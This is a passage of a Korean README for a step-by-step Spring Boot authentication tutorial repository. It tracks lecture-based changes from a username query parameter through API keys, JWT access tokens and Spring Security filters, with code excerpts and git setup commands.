| [`043`](#043--로그아웃-쿠키-삭제) · [코드](https://github.com/zoek1211/auth/tree/043) | 로그아웃 DELETE /api/v1/members/logout, `Rq.deleteCookie` (56강: Swagger 에서 로그인·로그아웃) | 55~56강 | [`055`](https://github.com/jhs512/p-14181-2/tree/055), [`055-2`](https://github.com/jhs512/p-14181-2/tree/055-2) | [#33](https://github.com/zoek1211/auth/issues/33) |
| [`044`](#044--swagger-authorize-버튼-securityscheme) · [코드](https://github.com/zoek1211/auth/tree/044) | Swagger `@SecurityScheme`(bearerAuth) + 컨트롤러 `@SecurityRequirement` → Authorize 버튼 | 57~58강 | [`057`](https://github.com/jhs512/p-14181-2/tree/057), [`057-2`](https://github.com/jhs512/p-14181-2/tree/057-2) | [#34](https://github.com/zoek1211/auth/issues/34) |
| [`045`](#045--쿠키-삭제-리팩토링-setcookie-빈-값--삭제) · [코드](https://github.com/zoek1211/auth/tree/045) | 쿠키 삭제 리팩토링: `setCookie` 빈 값 = 삭제, `deleteCookie` = `setCookie(name, null)` | 59강 | [`059`](https://github.com/jhs512/p-14181-2/tree/059) | [#35](https://github.com/zoek1211/auth/issues/35) |
| [`046`](#046--jjwt--authtokenservice--jwt-생성) · [코드](https://github.com/zoek1211/auth/tree/046) | jjwt 0.13.0 + 빈 `AuthTokenService` + jjwt 로 JWT 생성 테스트 (60~63강 이론은 README) | 60~65강 | [`064`](https://github.com/jhs512/p-14181-2/tree/064), [`065`](https://github.com/jhs512/p-14181-2/tree/065) | [#36](https://github.com/zoek1211/auth/issues/36) |
| [`047`](#047--utjwttostring) · [코드](https://github.com/zoek1211/auth/tree/047) | `Ut.jwt.toString(secret, expireSeconds, body)` — jjwt 빌더를 유틸로 | 66강 | [`066`](https://github.com/jhs512/p-14181-2/tree/066) | [#37](https://github.com/zoek1211/auth/issues/37) |
| [`048`](#048--authtokenservicegenaccesstoken) · [코드](https://github.com/zoek1211/auth/tree/048) | `AuthTokenService.genAccessToken(member)` — payload {id, username} | 67~68강 | [`068`](https://github.com/jhs512/p-14181-2/tree/068) | [#38](https://github.com/zoek1211/auth/issues/38) |
| [`049`](#049--jwt-검증payload-추출-utjwtisvalid--payload) · [코드](https://github.com/zoek1211/auth/tree/049) | JWT 검증·payload 추출: `Ut.jwt.isValid`, `Ut.jwt.payload` + 위조·조작·만료 테스트 | 69~71강 | [`069`](https://github.com/jhs512/p-14181-2/tree/069), [`070`](https://github.com/jhs512/p-14181-2/tree/070), [`071`](https://github.com/jhs512/p-14181-2/tree/071) | [#39](https://github.com/zoek1211/auth/issues/39) |
| [`050`](#050--authtokenservicepayload) · [코드](https://github.com/zoek1211/auth/tree/050) | `AuthTokenService.payload(accessToken)` — {id, username} 만, 무효면 null | 72강 | [`072`](https://github.com/jhs512/p-14181-2/tree/072) | [#40](https://github.com/zoek1211/auth/issues/40) |
| [`051`](#051--시크릿-키만료기간을-설정-파일로) · [코드](https://github.com/zoek1211/auth/tree/051) | 시크릿·만료(20분)를 `application.yaml` `custom.*` 로, `@Value` | 73강 | [`073`](https://github.com/jhs512/p-14181-2/tree/073) | [#41](https://github.com/zoek1211/auth/issues/41) |
| [`052`](#052--로그인-시-accesstoken-발급-로그아웃-시-삭제) · [코드](https://github.com/zoek1211/auth/tree/052) | 로그인 시 accessToken 발급(본문 + 쿠키), 로그아웃 시 삭제, AuthTokenService package-private | 74강 | [`074`](https://github.com/jhs512/p-14181-2/tree/074), [`074-2`](https://github.com/jhs512/p-14181-2/tree/074-2) | [#42](https://github.com/zoek1211/auth/issues/42) |
| [`053`](#053--getactor-accesstoken-우선-apikey-필수) · [코드](https://github.com/zoek1211/auth/tree/053) | `Rq.getActor`: accessToken 우선, apiKey 필수 (헤더 `Bearer {apiKey} {accessToken}`, 쿠키 2개) | 75강 | [`075`](https://github.com/jhs512/p-14181-2/tree/075) | [#43](https://github.com/zoek1211/auth/issues/43) |
| [`054`](#054--정리-v4-강의-코드와-다른-점) · [코드](https://github.com/zoek1211/auth/tree/054) | 정리: V4 강의 코드와 다른 점, 계획 체크, README 개요·흐름도·실행 방법·Q&A | - | - | - |
| [`055`](SPEC-V5.md) · [코드](https://github.com/zoek1211/auth/tree/055) | docs: V5 스펙·계획 (`SPEC-V5.md`, `tasks/plan-v5.md`), 이슈 #44~#61 | - | - | - |
| [`056`](#056--accesstoken-이-유효하면-apikey-가-틀려도-글-작성-성공) · [코드](https://github.com/zoek1211/auth/tree/056) | accessToken 이 유효하면 apiKey 가 틀려도 글 작성 성공 (테스트로 확인) | 76~81강 | [`081`](https://github.com/jhs512/p-14181-2/tree/081) | [#44](https://github.com/zoek1211/auth/issues/44) |
| [`057`](#057--db-조회-없이-accesstoken-으로-회원-객체-생성) · [코드](https://github.com/zoek1211/auth/tree/057) | DB 조회 없이 payload 로 `new Member(id, username)` — 유효 토큰 인증 SQL 0회 | 82~84강 | [`084`](https://github.com/jhs512/p-14181-2/tree/084), [`084-2`](https://github.com/jhs512/p-14181-2/tree/084-2) | [#45](https://github.com/zoek1211/auth/issues/45) |
| [`058`](#058--글-작성-응답의-작성자-이름--findbyid-임시) · [코드](https://github.com/zoek1211/auth/tree/058) | 글 작성 응답의 작성자 이름 — `findById` (임시) | 85강 | [`085`](https://github.com/jhs512/p-14181-2/tree/085) | [#46](https://github.com/zoek1211/auth/issues/46) |
| [`059`](#059--jwt-claims-에-name-추가-글-작성은-다시-rqgetactor-만) · [코드](https://github.com/zoek1211/auth/tree/059) | JWT claims 에 `name` 추가, 글 작성은 다시 `rq.getActor()` 만 | 86강 | [`086`](https://github.com/jhs512/p-14181-2/tree/086), [`086-2`](https://github.com/jhs512/p-14181-2/tree/086-2), [`086-3`](https://github.com/jhs512/p-14181-2/tree/086-3) | [#47](https://github.com/zoek1211/auth/issues/47) |
| [`060`](#060--내-정보는-최신성-보장--findbyid) · [코드](https://github.com/zoek1211/auth/tree/060) | 내 정보는 최신성 보장 — `findById` | 87강 | [`087`](https://github.com/jhs512/p-14181-2/tree/087) | [#48](https://github.com/zoek1211/auth/issues/48) |
| [`061`](#061--액세스-토큰이-무효하면-apikey-로-재발급-응답-헤더--쿠키) · [코드](https://github.com/zoek1211/auth/tree/061) | 무효 accessToken + 유효 apiKey → 새 토큰을 `Authorization` 응답 헤더 + 쿠키로 재발급 | 88강 | [`088`](https://github.com/jhs512/p-14181-2/tree/088), [`088-2`](https://github.com/jhs512/p-14181-2/tree/088-2) | [#49](https://github.com/zoek1211/auth/issues/49) |
| [`062`](#062--실제-만료--재발급-확인-postman-응답-헤더로-토큰-갱신) · [코드](https://github.com/zoek1211/auth/tree/062) | 실제 만료(10초 실험) → 재발급 확인, Postman 이 응답 헤더로 토큰 갱신 | 89강 | [`089`](https://github.com/jhs512/p-14181-2/tree/089), [`089-2`](https://github.com/jhs512/p-14181-2/tree/089-2) | [#50](https://github.com/zoek1211/auth/issues/50) |
| [`063`](#063--관리자용-회원-다건조회-get-apiv1admmembers) · [코드](https://github.com/zoek1211/auth/tree/063) | 관리자용 회원 다건조회 `GET /api/v1/adm/members` + `MemberWithUsernameDto` | 90강 | [`090`](https://github.com/jhs512/p-14181-2/tree/090), [`090-2`](https://github.com/jhs512/p-14181-2/tree/090-2), [`090-3`](https://github.com/jhs512/p-14181-2/tree/090-3) | [#51](https://github.com/zoek1211/auth/issues/51) |
| [`064`](#064--내-정보-응답-간소화-memberwithusernamedto-rsdata-없이) · [코드](https://github.com/zoek1211/auth/tree/064) | 내 정보 응답 간소화 (`MemberWithUsernameDto`, RsData 없이) | 91강 | [`091`](https://github.com/jhs512/p-14181-2/tree/091), [`091-2`](https://github.com/jhs512/p-14181-2/tree/091-2) | [#52](https://github.com/zoek1211/auth/issues/52) |
| [`065`](#065--관리자용-회원-단건조회-get-apiv1admmembersid) · [코드](https://github.com/zoek1211/auth/tree/065) | 관리자용 회원 단건조회 `GET /api/v1/adm/members/{id}` | 92강 | [`092`](https://github.com/jhs512/p-14181-2/tree/092), [`092-2`](https://github.com/jhs512/p-14181-2/tree/092-2) | [#53](https://github.com/zoek1211/auth/issues/53) |
| [`066`](#066--관리자-api-는-관리자만--memberisadmin-403-1) · [코드](https://github.com/zoek1211/auth/tree/066) | 관리자 API 는 관리자만 — `Member.isAdmin()`, 403-1 | 93강 | [`093`](https://github.com/jhs512/p-14181-2/tree/093), [`093-2`](https://github.com/jhs512/p-14181-2/tree/093-2) | [#54](https://github.com/zoek1211/auth/issues/54) |
| [`067`](#067--관리자용-글-수-get-apiv1admpostscount) · [코드](https://github.com/zoek1211/auth/tree/067) | 관리자용 글 수 `GET /api/v1/adm/posts/count` | 94~95강 | [`094`](https://github.com/jhs512/p-14181-2/tree/094), [`094-2`](https://github.com/jhs512/p-14181-2/tree/094-2), [`094-3`](https://github.com/jhs512/p-14181-2/tree/094-3) | [#55](https://github.com/zoek1211/auth/issues/55) |
| [`068`](#068--스프링-시큐리티-도입--securityconfig-전부-허용-csrf-off-h2-iframe) · [코드](https://github.com/zoek1211/auth/tree/068) | 스프링 시큐리티 도입 + `SecurityConfig` (전부 허용, CSRF off, H2 iframe) | 96~103강 | [`096`](https://github.com/jhs512/p-14181-2/tree/096), [`097`](https://github.com/jhs512/p-14181-2/tree/097) | [#56](https://github.com/zoek1211/auth/issues/56) |
| [`069`](#069--비밀번호-암호화-bcrypt-checkpassword) · [코드](https://github.com/zoek1211/auth/tree/069) | 비밀번호 BCrypt 암호화, `checkPassword` (401-1) | 104강 | [`104`](https://github.com/jhs512/p-14181-2/tree/104) | [#57](https://github.com/zoek1211/auth/issues/57) |
| [`070`](#070--customauthenticationfilter-를-시큐리티-체인에-끼우기-로그-레벨-debug) · [코드](https://github.com/zoek1211/auth/tree/070) | `CustomAuthenticationFilter` 를 `UsernamePasswordAuthenticationFilter` 앞에 + 로그 DEBUG | 105~107강 | [`105`](https://github.com/jhs512/p-14181-2/tree/105)~[`105-4`](https://github.com/jhs512/p-14181-2/tree/105-4), [`107`](https://github.com/jhs512/p-14181-2/tree/107)~[`107-3`](https://github.com/jhs512/p-14181-2/tree/107-3) | [#58](https://github.com/zoek1211/auth/issues/58) |
| [`071`](#071--필터가-apikeyaccesstoken-을-읽는다--passwordencoder-를-appconfig-로-순환참조-해결) · [코드](https://github.com/zoek1211/auth/tree/071) | 필터가 apiKey·accessToken 읽기 + `PasswordEncoder` 를 `AppConfig` 로 (순환참조 해결) | 108~109강 | [`108`](https://github.com/jhs512/p-14181-2/tree/108), [`108-2`](https://github.com/jhs512/p-14181-2/tree/108-2) | [#59](https://github.com/zoek1211/auth/issues/59) |
| [`072`](#072--인증-정보가-없는-요청은-필터가-그냥-통과시킨다) · [코드](https://github.com/zoek1211/auth/tree/072) | 인증 정보가 없는 요청은 필터 통과 | 110강 | [`110`](https://github.com/jhs512/p-14181-2/tree/110) | [#60](https://github.com/zoek1211/auth/issues/60) |
| [`073`](#073--필터에서-인증재발급-실패하면-필터가-json-응답-입구컷) · [코드](https://github.com/zoek1211/auth/tree/073) | 필터에서 인증·재발급, 실패하면 필터가 401 JSON (입구컷) | 111~112강 | [`111`](https://github.com/jhs512/p-14181-2/tree/111), [`112`](https://github.com/jhs512/p-14181-2/tree/112) | [#61](https://github.com/zoek1211/auth/issues/61) |
| [`074`](#074--정리-v5-강의-코드와-다른-점) · [코드](https://github.com/zoek1211/auth/tree/074) | 정리: V5 강의 코드와 다른 점, 계획 체크, README 개요·실행 방법·Q&A | - | - | - |
| [`075`](#단계-요약표) · [코드](https://github.com/zoek1211/auth/tree/075) | docs: 단계 요약표 태그에 README 섹션 링크 | - | - | - |
| [`076`](#한눈에-보기) · [코드](https://github.com/zoek1211/auth/tree/076) | docs: 한눈에 보기를 V5(073) 기준으로 갱신 | - | - | - |
| [`077`](SPEC-V6.md) · [코드](https://github.com/zoek1211/auth/tree/077) | docs: V6 스펙·계획 (`SPEC-V6.md`, `tasks/plan-v6.md`), 이슈 #62~#69 | - | - | - |
| [`078`](#078--필터-인증-성공을-securitycontextholder-에-알린다) · [코드](https://github.com/zoek1211/auth/tree/078) | 필터 인증 성공을 `SecurityContextHolder` 에 (`User`) | 113~114강 | [`114`](https://github.com/jhs512/p-14181-2/tree/114) | [#62](https://github.com/zoek1211/auth/issues/62) |
| [`079`](#079--securityuser--회원-idname-을-담는-시큐리티-사용자) · [코드](https://github.com/zoek1211/auth/tree/079) | `SecurityUser` (id·name) | 115~117강 | [`115`](https://github.com/jhs512/p-14181-2/tree/115) | [#63](https://github.com/zoek1211/auth/issues/63) |
| [`080`](#080--관리자는-role_admin-권한) · [코드](https://github.com/zoek1211/auth/tree/080) | 관리자는 `ROLE_ADMIN` 권한 | 118강 | [`118`](https://github.com/jhs512/p-14181-2/tree/118) | [#64](https://github.com/zoek1211/auth/issues/64) |
| [`081`](#081--apiadm-은-hasroleadmin--시큐리티-기본-실패-응답-재현) · [코드](https://github.com/zoek1211/auth/tree/081) | `/api/*/adm/**` 은 `hasRole("ADMIN")` — 시큐리티 기본 실패 응답 재현 | 119강 | [`119`](https://github.com/jhs512/p-14181-2/tree/119), [`119-2`](https://github.com/jhs512/p-14181-2/tree/119-2) | [#65](https://github.com/zoek1211/auth/issues/65) |
| [`082`](#082--시큐리티-인증인가-실패-응답을-rsdata-json-으로) · [코드](https://github.com/zoek1211/auth/tree/082) | 시큐리티 실패 응답을 RsData JSON 으로 (EntryPoint·AccessDeniedHandler) | 119강 | [`119-3`](https://github.com/jhs512/p-14181-2/tree/119-3) | [#66](https://github.com/zoek1211/auth/issues/66) |
| [`083`](#083--관리자-액션의-수동-인가-코드-제거) · [코드](https://github.com/zoek1211/auth/tree/083) | 관리자 액션의 수동 인가 코드 제거 | 119강 | [`119-4`](https://github.com/jhs512/p-14181-2/tree/119-4) | [#67](https://github.com/zoek1211/auth/issues/67) |
| [`084`](#084--로그인-필요-api-를-선언적으로-api-authenticated) · [코드](https://github.com/zoek1211/auth/tree/084) | 로그인 필요 API 를 선언적으로 (`/api/*/**` authenticated) + 121강 실험 | 120~121강 | [`120`](https://github.com/jhs512/p-14181-2/tree/120), [`120-2`](https://github.com/jhs512/p-14181-2/tree/120-2), [`121`](https://github.com/jhs512/p-14181-2/tree/121), [`121-2`](https://github.com/jhs512/p-14181-2/tree/121-2) | [#68](https://github.com/zoek1211/auth/issues/68) |
| [`085`](#085--rqgetactor-는-필터가-넣은-회원을-꺼내기만-requestscope) · [코드](https://github.com/zoek1211/auth/tree/085) | `Rq.getActor()` 는 필터가 넣은 회원을 꺼내기만 (`@RequestScope`) | 122강 | [`122`](https://github.com/jhs512/p-14181-2/tree/122) | [#69](https://github.com/zoek1211/auth/issues/69) |
| [`086`](#086--정리-v6-강의-코드와-다른-점) · [코드](https://github.com/zoek1211/auth/tree/086) | 정리: V6 강의 코드와 다른 점, 계획 체크, README 개요·한눈에 보기·실행 방법·Q&A | - | - | - |
| [`087`](#로그인부터-글-수정까지의-흐름) · [코드](https://github.com/zoek1211/auth/tree/087) | docs: 흐름도가 그려지지 않던 문제 — mermaid 텍스트의 세미콜론 | - | - | - |
| [`088`](#로그인부터-글-수정까지의-흐름) · [코드](https://github.com/zoek1211/auth/tree/088) | docs: 흐름도를 로그인·글 수정 두 그림으로 나누고 글자 키우기 | - | - | - |
| [`089`](#로그인부터-글-수정까지의-흐름) · [코드](https://github.com/zoek1211/auth/tree/089) | docs: 흐름도의 mermaid init 지시문 제거 | - | - | - |
| [`090`](SPEC-V7.md) · [코드](https://github.com/zoek1211/auth/tree/090) | docs: V7 스펙·계획 (`SPEC-V7.md`, `tasks/plan-v7.md`), 이슈 #70~#81 | - | - | - |
| [`091`](#091--rqgetactor-는-시큐리티-principal-로부터-회원-복원-requestscope-제거) · [코드](https://github.com/zoek1211/auth/tree/091) | `Rq.getActor()` 는 시큐리티 Principal 로부터 회원 복원, `@RequestScope` 제거 | 123~124강 | [`123`](https://github.com/jhs512/p-14181-2/tree/123) | [#70](https://github.com/zoek1211/auth/issues/70) |
| [`092`](#092--필터의-오류-json-을-jackson-으로-objectmapper-주입) · [코드](https://github.com/zoek1211/auth/tree/092) | 필터의 오류 JSON 을 Jackson 으로 (`ObjectMapper` 주입) | 125강 | [`125`](https://github.com/jhs512/p-14181-2/tree/125), [`125-2`](https://github.com/jhs512/p-14181-2/tree/125-2) | [#71](https://github.com/zoek1211/auth/issues/71) |
| [`093`](#093--시큐리티-401403-json-도-jackson-으로) · [코드](https://github.com/zoek1211/auth/tree/093) | 시큐리티 401/403 JSON 도 Jackson 으로 | 125강 | [`125-3`](https://github.com/jhs512/p-14181-2/tree/125-3) | [#72](https://github.com/zoek1211/auth/issues/72) |
| [`094`](#094--utjsontostring--어디서든-json-화) · [코드](https://github.com/zoek1211/auth/tree/094) | `Ut.json.toString` — 어디서든 JSON 화 | 126강 | [`126`](https://github.com/jhs512/p-14181-2/tree/126) | [#73](https://github.com/zoek1211/auth/issues/73) |
| [`095`](#095--utjson-이-스프링-부트의-objectmapper-를-쓴다-appconfig-를-바라보는-구조) · [코드](https://github.com/zoek1211/auth/tree/095) | `Ut.json` 이 스프링 부트의 `ObjectMapper` 를 쓴다 (`AppConfig` 를 바라봄) | 127강 | [`127`](https://github.com/jhs512/p-14181-2/tree/127) | [#74](https://github.com/zoek1211/auth/issues/74) |
| [`096`](#096--ut-가-appconfig-를-모르게-appconfig-가-넣어-준다) · [코드](https://github.com/zoek1211/auth/tree/096) | `Ut` 가 `AppConfig` 를 모르게 (`@PostConstruct` 로 넣어 줌) | 127강 | [`127-2`](https://github.com/jhs512/p-14181-2/tree/127-2) | [#75](https://github.com/zoek1211/auth/issues/75) |
| [`097`](#097--액션-operationtransactional-점검을-테스트로) · [코드](https://github.com/zoek1211/auth/tree/097) | 액션 `@Operation`·`@Transactional` 점검을 테스트로 | 128강 | [`128`](https://github.com/jhs512/p-14181-2/tree/128) | [#76](https://github.com/zoek1211/auth/issues/76) |
| [`098`](#098--rest-api-에서-안-쓰는-시큐리티-기능-끄기) · [코드](https://github.com/zoek1211/auth/tree/098) | REST API 에서 안 쓰는 시큐리티 기능 끄기 | 129강 | [`129`](https://github.com/jhs512/p-14181-2/tree/129) | [#77](https://github.com/zoek1211/auth/issues/77) |
| [`099`](#099--customuserdetailsservice--withuserdetails-관리자-테스트) · [코드](https://github.com/zoek1211/auth/tree/099) | `CustomUserDetailsService` + `@WithUserDetails` (관리자 테스트) | 130강 | [`130`](https://github.com/jhs512/p-14181-2/tree/130), [`130-2`](https://github.com/jhs512/p-14181-2/tree/130-2) | [#78](https://github.com/zoek1211/auth/issues/78) |
| [`100`](#100--나머지-테스트에도-withuserdetails) · [코드](https://github.com/zoek1211/auth/tree/100) | 나머지 테스트에도 `@WithUserDetails` | 130강 | [`130-3`](https://github.com/jhs512/p-14181-2/tree/130-3) | [#79](https://github.com/zoek1211/auth/issues/79) |
| [`101`](#101--쿠키-securesamesitestrictmax-age1년) · [코드](https://github.com/zoek1211/auth/tree/101) | 쿠키 `Secure`·`SameSite=Strict`·`Max-Age=1년` | 131강 | [`131`](https://github.com/jhs512/p-14181-2/tree/131) | [#80](https://github.com/zoek1211/auth/issues/80) |
| [`102`](#102--cors-를-시큐리티로-webmvcconfig-삭제) · [코드](https://github.com/zoek1211/auth/tree/102) | CORS 를 시큐리티로, `WebMvcConfig` 삭제 | 132강 | [`132`](https://github.com/jhs512/p-14181-2/tree/132) | [#81](https://github.com/zoek1211/auth/issues/81) |
| [`103`](#103--정리-v7-강의-코드와-다른-점) · [코드](https://github.com/zoek1211/auth/tree/103) | 정리: V7 강의 코드와 다른 점, 계획 체크, README 개요·한눈에 보기·실행 방법·Q&A | - | - | - |

---

## 001 · 스펙과 구현 계획

- [`SPEC.md`](https://github.com/zoek1211/auth/blob/001/SPEC.md) — 목표, 최종 API 계약, 성공 기준, 범위 밖 항목
- [`tasks/plan.md`](https://github.com/zoek1211/auth/blob/001/tasks/plan.md) — 구현 순서, 설계 결정, 위험 요소
- 작업 단위는 GitHub 이슈 [#1 ~ #7](https://github.com/zoek1211/auth/issues) 로 관리합니다.

## 002 · 068 기반 코드 가져오기

> 변경분: [`001...002`](https://github.com/zoek1211/auth/compare/001...002)

[p-14172-2 `068`](https://github.com/jhs512/p-14172-2/tree/068) (글/댓글 REST API) 을 그대로 가져와 출발점으로 삼았습니다.

```bash
git remote add base https://github.com/jhs512/p-14172-2
git checkout -b temp
git fetch --no-tags base refs/tags/068
git merge --no-edit --allow-unrelated-histories FETCH_HEAD
# 충돌 해결: Gradle Wrapper 는 우리 것(HEAD), 나머지는 068(theirs)
git checkout HEAD -- gradle/wrapper gradlew.bat
git checkout --theirs -- .gitignore build.gradle.kts src/main/resources/application.yaml
git rm src/main/java/com/back/AuthApplication.java src/test/java/com/back/AuthApplicationTests.java
# build.gradle.kts: Spring Boot 4.1.2 → 4.2.0, description → "auth"
git checkout main && git merge --squash temp   # 068 의 히스토리 없이 한 커밋으로
```

**바꾼 점**
- Spring Boot `4.1.2` → **`4.2.0`** (기존 저장소 버전 유지), Gradle Wrapper 9.9.3 유지
- `AuthApplication` 제거 → 068 의 [`BackApplication`](https://github.com/zoek1211/auth/blob/002/src/main/java/com/back/BackApplication.java) 사용
- 기반 코드 이해를 돕는 공부용 주석 추가
  - [`RsData`](https://github.com/zoek1211/auth/blob/002/src/main/java/com/back/global/rsData/RsData.java) — resultCode 앞자리 = HTTP 상태코드 규칙
  - [`ResponseAspect`](https://github.com/zoek1211/auth/blob/002/src/main/java/com/back/global/aspect/ResponseAspect.java) — RsData 반환 시 상태코드 자동 설정 (예외 시엔 동작 안 함 → 이후 단계의 포인트)
  - [`GlobalExceptionHandler`](https://github.com/zoek1211/auth/blob/002/src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java) — 예외 → RsData 오류 응답
  - [`BaseInitData`](https://github.com/zoek1211/auth/blob/002/src/main/java/com/back/global/initData/BaseInitData.java) — `self` 프록시 트릭
  - [`BaseEntity`](https://github.com/zoek1211/auth/blob/002/src/main/java/com/back/global/jpa/entity/BaseEntity.java) — 공통 id/생성일/수정일

**코드 읽기 — 068 의 구조**

```
com.back
├── BackApplication               @SpringBootApplication + @EnableJpaAuditing(생성일/수정일 자동 기록)
├── domain
│   └── post
│       ├── post                  글: controller / dto / entity / repository / service
│       └── postComment           댓글: controller / dto / entity
└── global                        도메인과 무관한 공통 코드
    ├── aspect/ResponseAspect     RsData 반환 → HTTP 상태코드
    ├── globalExceptionHandler    예외 → RsData 오류 응답
    ├── initData/BaseInitData     dev/test 실행 시 샘플 데이터
    ├── jpa/entity/BaseEntity     id, createDate, modifyDate
    └── rsData/RsData             공통 응답 포장지
```

도메인 코드(`domain`)와 공통 코드(`global`)를 나눠 두었기 때문에,
이후 단계에서 `domain/member` 를 추가하고 `global/exception` 을 추가하는 식으로 자연스럽게 확장됩니다.

**확인**: `./gradlew test` — 068 의 기존 테스트 전부 통과

## 003 · Member 엔티티와 샘플 회원

> 변경분: [`002...003`](https://github.com/zoek1211/auth/compare/002...003) · 강의 4강

인증/인가를 하려면 먼저 **"누구인지"를 저장할 회원**이 있어야 합니다.

| 용어 | 의미 |
|---|---|
| 로그인 | 신분증을 발급받는 행위 |
| 인증 | 요청에 신분증이 있는지, 유효한지 확인하고 요청자가 누구인지 알아내는 것 |
| 인가 | 그 요청자가 이 일을 할 권한이 있는지 확인하는 것 |

**바꾼 점**
- [`Member`](https://github.com/zoek1211/auth/blob/003/src/main/java/com/back/domain/member/member/entity/Member.java) — `username`, `password`, `nickname`, `getName()`(= nickname)
- [`MemberRepository`](https://github.com/zoek1211/auth/blob/003/src/main/java/com/back/domain/member/member/repository/MemberRepository.java) — `findByUsername`
- [`MemberService`](https://github.com/zoek1211/auth/blob/003/src/main/java/com/back/domain/member/member/service/MemberService.java) — `count`, `join`, `findByUsername`
- [`BaseInitData`](https://github.com/zoek1211/auth/blob/003/src/main/java/com/back/global/initData/BaseInitData.java) — `work1` 샘플 회원 5명(`system`, `admin`, `user1~3`, 비번 `1234`), `work2` 기존 글/댓글
- (강의에 없음) [`MemberServiceTest`](https://github.com/zoek1211/auth/blob/003/src/test/java/com/back/domain/member/member/service/MemberServiceTest.java) — 샘플 회원 전제를 테스트로 고정

**핵심 코드**

```java
// domain/member/member/repository/MemberRepository.java
public interface MemberRepository extends JpaRepository<Member, Integer> {
    // 메서드 이름만으로 SELECT * FROM member WHERE username = ? 가 만들어진다.
    // 없을 수도 있으므로 null 대신 Optional 로 받는다.
    Optional<Member> findByUsername(String username);
}
```

**코드 읽기**
- `Member` 는 `BaseEntity` 를 상속해서 `id`, `createDate`, `modifyDate` 를 따로 선언하지 않습니다.
- `getName()` 은 지금은 `nickname` 을 그대로 돌려줍니다. 화면 이름 규칙이 바뀌어도 호출하는 쪽(DTO)은 그대로 두려고 한 번 감쌌습니다.
- 컨트롤러는 리포지터리를 직접 쓰지 않고 `MemberService` 를 거칩니다. 나중에 로직(가입 시 검증, 암호화 등)이 붙을 자리입니다.
- 샘플 회원 순서가 곧 id 입니다 → **user1 = 3, user2 = 4, user3 = 5**. 테스트와 응답의 `authorId` 를 읽을 때 기억해 두세요.

> 아직 username 중복 체크(unique)는 없습니다. apiKey 단계(008)에서 함께 추가합니다.

**확인**: `./gradlew test` — 17개 통과

## 004 · 글·댓글 작성자와 DTO

> 변경분: [`003...004`](https://github.com/zoek1211/auth/compare/003...004) · 강의 5~8강

글과 댓글에 **작성자(author)** 를 붙이고, 응답에는 작성자 정보를 **꼭 필요한 만큼만** 담습니다.

**바꾼 점**
- [`Post.author`](https://github.com/zoek1211/auth/blob/004/src/main/java/com/back/domain/post/post/entity/Post.java), [`PostComment.author`](https://github.com/zoek1211/auth/blob/004/src/main/java/com/back/domain/post/postComment/entity/PostComment.java) — `@ManyToOne(fetch = LAZY)` (처음부터 LAZY)
- [`PostService`](https://github.com/zoek1211/auth/blob/004/src/main/java/com/back/domain/post/post/service/PostService.java) — `write(author, ...)`, `writeComment(author, ...)`
- [`PostDto`](https://github.com/zoek1211/auth/blob/004/src/main/java/com/back/domain/post/post/dto/PostDto.java) — `authorId`, `authorName` 추가
- [`PostCommentDto`](https://github.com/zoek1211/auth/blob/004/src/main/java/com/back/domain/post/postComment/dto/PostCommentDto.java) — `authorId`, `authorName`, `postId` 추가
- [`ApiV1PostController.write`](https://github.com/zoek1211/auth/blob/004/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java), [`ApiV1PostCommentController.write`](https://github.com/zoek1211/auth/blob/004/src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java) — 작성자를 **임시로 user1 고정**
- [`BaseInitData.work2`](https://github.com/zoek1211/auth/blob/004/src/main/java/com/back/global/initData/BaseInitData.java) — 글1·2=user1, 글3=user2 / 댓글 1-1·1-2=user1, 1-3=user2, 2-1·2-2=user3
- 테스트: 조회/작성 응답에 새 필드 검증 추가 ([글](https://github.com/zoek1211/auth/blob/004/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java), [댓글](https://github.com/zoek1211/auth/blob/004/src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java))

**핵심 코드**

```java
// domain/post/post/entity/Post.java
@ManyToOne(fetch = LAZY) // 글 N : 회원 1 → post 테이블에 author_id FK. LAZY → author 를 실제로 쓸 때 조회
private Member author;
```

```java
// domain/post/post/controller/ApiV1PostController.java (004 시점)
public RsData<PostDto> write(@RequestBody @Valid PostWriteReqBody reqBody) {
    // 임시: 아직 "누가 요청했는지" 알 방법이 없어서 작성자를 user1 로 고정한다.
    Member actor = memberService.findByUsername("user1").get();

    Post post = postService.write(actor, reqBody.title, reqBody.content);

    return new RsData<>("201-1", "%d번 글이 작성되었습니다.".formatted(post.getId()), new PostDto(post));
}
```

**코드 읽기**
- `@ManyToOne` 의 기본값은 `EAGER` 입니다. 글 목록을 조회할 때마다 작성자까지 매번 끌고 오지 않도록 처음부터 `LAZY` 로 둡니다.
- LAZY 라서 `author` 는 처음엔 **프록시**이고, `post.getAuthor().getName()` 을 호출하는 순간 조회됩니다.
  그래서 DTO 변환은 **트랜잭션 안에서** 해야 합니다 (컨트롤러 메서드의 `@Transactional(readOnly = true)`).
- `authorId` 는 프록시에서도 쿼리 없이 꺼낼 수 있습니다 (프록시가 id 는 이미 알고 있음).

**최소공개원칙** — 4번 댓글 응답

```json
{ "id": 4, "createDate": "...", "modifyDate": "...",
  "authorId": 5, "authorName": "유저3", "postId": 2, "content": "댓글 2-1" }
```

엔티티를 통째로 넣으면 `author`(→ password 등) · `post`(→ 글 작성자 → ...)까지 줄줄이 노출되고,
엔티티가 바뀔 때마다 API 스펙도 바뀝니다. DTO 는 **응답에 내보낼 필드를 직접 고르는 곳**입니다.

> **남은 문제**: 누가 요청하든 작성자가 user1 → 다음 단계에서 요청에 "신분 정보"를 실어 보냅니다.

**확인**: `./gradlew test` — 17개 통과

## 005 · username 으로 요청자 식별

> 변경분: [`004...005`](https://github.com/zoek1211/auth/compare/004...005) · 강의 9강

스프링부트(서버)는 **금붕어**입니다. 기억력이 없어서 요청만 보고는 누가 보냈는지 모릅니다.
그래서 요청에 **"나는 누구다"(인증정보, 신분증)** 를 실어 보내야 합니다. 첫 시도는 `username` 입니다.

```http
POST /api/v1/posts?username=user1
Content-Type: application/json

{ "title": "제목", "content": "내용" }
```

**바꾼 점**
- [`ApiV1PostController.write`](https://github.com/zoek1211/auth/blob/005/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java) — `@NotBlank String username` 파라미터, 해당 회원을 작성자로
  - 클래스에 `@Validated` 추가 → 파라미터 검증 동작
